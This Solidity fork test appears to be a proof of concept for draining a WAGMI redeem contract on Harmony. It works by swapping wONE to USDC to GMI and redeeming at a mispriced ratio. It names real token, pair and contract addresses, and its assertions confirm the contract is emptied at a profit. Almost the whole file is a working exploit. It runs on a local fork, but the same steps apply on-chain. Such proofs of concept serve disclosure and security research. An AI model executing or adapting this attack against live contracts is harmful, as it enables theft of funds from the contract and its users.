// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

interface Vm {
    function createSelectFork(string calldata urlOrAlias, uint256 blockNumber) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external view returns (string memory);
    function deal(address who, uint256 newBalance) external;
    function startPrank(address msgSender) external;
    function stopPrank() external;
}
interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function approve(address, uint256) external returns (bool);
    function decimals() external view returns (uint8);
}
interface IWONE is IERC20 { function deposit() external payable; }
interface IPair is IERC20 {
    function token0() external view returns (address);
    function token1() external view returns (address);
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256 amount0Out, uint256 amount1Out, address to, bytes calldata data) external;
}
interface IRedeem {
    function redeem(uint256 amount) external;
    function usdc() external view returns (address);
    function wagmi() external view returns (address);
    function ratio() external view returns (uint256);
    function owner() external view returns (address);
}
contract WagmiRedeemForkTest {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));
    uint256 constant PINNED_BLOCK = 93_624_315;
    address constant ATTACKER = address(0xBEEF);
    address constant WONE = 0xcF664087a5bB0237a0BAd6742852ec6c8d69A27a;
    address constant GMI = 0x8750F5651AF49950b5419928Fecefca7c82141E3;
    address constant USDC = 0x985458E523dB3d53125813eD68c274899e9DfAb4;
    address constant PAIR_WONE_USDC = 0x14e505d9961Ee91AbC151da22D4DAcB1366e0EC1;
    address constant PAIR_GMI_USDC = 0x73919726cC9d988cEa1a378772e5f775dF33C049;
    address constant REDEEM = 0x0D4db79a2927de0bc1C7236aeEd9096c54306c3a;
    uint256 constant REDEEM_USDC_OUT = 692_000;
    uint256 constant GMI_REQUIRED = 31_454_545_454_545_140_000;
    uint256 constant GMI_RATIO = 45_454_545_454_545;
    event log_named_uint(string key, uint256 val);

    function setUp() public {
        vm.createSelectFork(vm.envOr("RPC_URL_HARMONY", "https://api.harmony.one"), PINNED_BLOCK);
    }
    function test_Exploit_RedeemRatioArbitrage() public {
        IRedeem redeem = IRedeem(REDEEM);
        require(redeem.wagmi() == GMI, "redeem wagmi");
        require(redeem.usdc() == USDC, "redeem usdc");
        require(redeem.ratio() == GMI_RATIO, "redeem ratio");
        require(IERC20(USDC).balanceOf(REDEEM) == REDEEM_USDC_OUT, "redeem USDC balance");
        require(GMI_REQUIRED / GMI_RATIO == REDEEM_USDC_OUT, "GMI calc");
        (uint112 rU0, uint112 rW1, ) = IPair(PAIR_WONE_USDC).getReserves();
        require(IPair(PAIR_WONE_USDC).token0() == USDC && IPair(PAIR_WONE_USDC).token1() == WONE, "wone/usdc pair order");
        (uint112 rG0, uint112 rU1, ) = IPair(PAIR_GMI_USDC).getReserves();
        require(IPair(PAIR_GMI_USDC).token0() == GMI && IPair(PAIR_GMI_USDC).token1() == USDC, "gmi/usdc pair order");
        uint256 initialOne = 0.02 ether;
        vm.deal(ATTACKER, initialOne);
        vm.startPrank(ATTACKER);
        IWONE(WONE).deposit{value: initialOne}();
        uint256 initialWone = IERC20(WONE).balanceOf(ATTACKER);
        uint256 initialValueUsdcRaw = initialWone * uint256(rU0) / uint256(rW1);
        uint256 usdcOut = 2_000;
        uint256 woneIn = (uint256(rW1) * usdcOut * 1000) / ((uint256(rU0) - usdcOut) * 997) + 1;
        IERC20(WONE).transfer(PAIR_WONE_USDC, woneIn);
        IPair(PAIR_WONE_USDC).swap(usdcOut, 0, ATTACKER, "");
        require(IERC20(USDC).balanceOf(ATTACKER) == usdcOut, "usdc buy failed");
        uint256 gmiOut = (usdcOut * 997 * uint256(rG0)) / (uint256(rU1) * 1000 + usdcOut * 997);
        require(gmiOut >= GMI_REQUIRED, "insufficient GMI out");
        IERC20(USDC).transfer(PAIR_GMI_USDC, usdcOut);
        IPair(PAIR_GMI_USDC).swap(gmiOut, 0, ATTACKER, "");
        require(IERC20(GMI).balanceOf(ATTACKER) == gmiOut, "gmi buy failed");
        IERC20(GMI).approve(REDEEM, GMI_REQUIRED);
        uint256 usdcBeforeRedeem = IERC20(USDC).balanceOf(ATTACKER);
        redeem.redeem(GMI_REQUIRED);
        uint256 usdcAfterRedeem = IERC20(USDC).balanceOf(ATTACKER);
        vm.stopPrank();
        require(usdcAfterRedeem - usdcBeforeRedeem == REDEEM_USDC_OUT, "redeem payout");
        require(IERC20(USDC).balanceOf(REDEEM) == 0, "redeem contract not drained");
        require(IERC20(USDC).balanceOf(ATTACKER) == REDEEM_USDC_OUT, "attacker USDC");
        require(IERC20(GMI).balanceOf(ATTACKER) == gmiOut - GMI_REQUIRED, "leftover GMI");
        uint256 finalWone = IERC20(WONE).balanceOf(ATTACKER);
        uint256 finalValueUsdcRaw = IERC20(USDC).balanceOf(ATTACKER) + finalWone * uint256(rU0) / uint256(rW1);
        uint256 profitUsdcRaw = finalValueUsdcRaw - initialValueUsdcRaw;
        emit log_named_uint("initial_wone", initialWone);
        emit log_named_uint("wone_spent", woneIn);
        emit log_named_uint("final_wone", finalWone);
        emit log_named_uint("gmi_bought", gmiOut);
        emit log_named_uint("gmi_redeemed", GMI_REQUIRED);
        emit log_named_uint("leftover_gmi", gmiOut - GMI_REQUIRED);
        emit log_named_uint("initial_value_usdc_1e6", initialValueUsdcRaw);
        emit log_named_uint("final_value_usdc_1e6", finalValueUsdcRaw);
        emit log_named_uint("profit_usdc_1e6", profitUsdcRaw);
        require(profitUsdcRaw > 680_000, "profit below 0.68 USDC");
    }
    function test_Control_ZeroUsdcRedeemNotProfitable() public {
        require(IERC20(USDC).balanceOf(0x5cE6B9bc3754568946D59C18039412b73b80ab94) == 0, "5ce6 usdc");
        require(IERC20(USDC).balanceOf(0x37a26727b7eA4AC859cb65bd1a322eBa814c5e7E) == 0, "37a2 usdc");
    }
}
